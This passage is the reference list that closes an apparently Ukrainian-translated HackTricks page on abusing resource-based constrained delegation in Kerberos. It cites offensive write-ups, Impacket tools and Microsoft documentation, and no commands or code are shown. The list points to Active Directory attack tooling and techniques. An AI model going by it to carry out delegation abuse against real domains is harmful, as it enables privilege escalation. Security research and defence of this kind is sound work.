- [4] [Netwrix — зловживання делегуванням з обмеженнями на основі ресурсів](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Керберозність убила домен: огляд атак на Kerberos](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (офіційний)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Коротка шпаргалка з Linux із актуальним синтаксисом](https://tldrbins.github.io/rbcd/)
- [8] [0xdf — HTB Bruno (підписування LDAP вимкнено → ретрансляція Kerberos до RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv — дослідження RBCD між доменами та лісами](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv — дослідження RBCD між доменами та лісами: частина 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Гілка Impacket від Synacktiv — cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn — огляд обмеженого делегування Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Відкриті специфікації Microsoft — S4U2Self між доменами](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Відкриті специфікації Microsoft — SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn — виявлення та усунення використання RC4 у Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Відкриті специфікації Microsoft — подробиці S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [Джеймс Форшоу — експлуатація RBCD за допомогою звичайного облікового запису користувача](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Гантер Вейд — зловживання обмеженим делегуванням без переходу протоколу для облікових записів без SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security — зловживання обмеженим делегуванням без переходу протоколу для облікових записів без SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Запит на злиття Impacket № 2324 — S4U2Proxy із U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU — використання ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn — Увімкнення журналювання подій Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
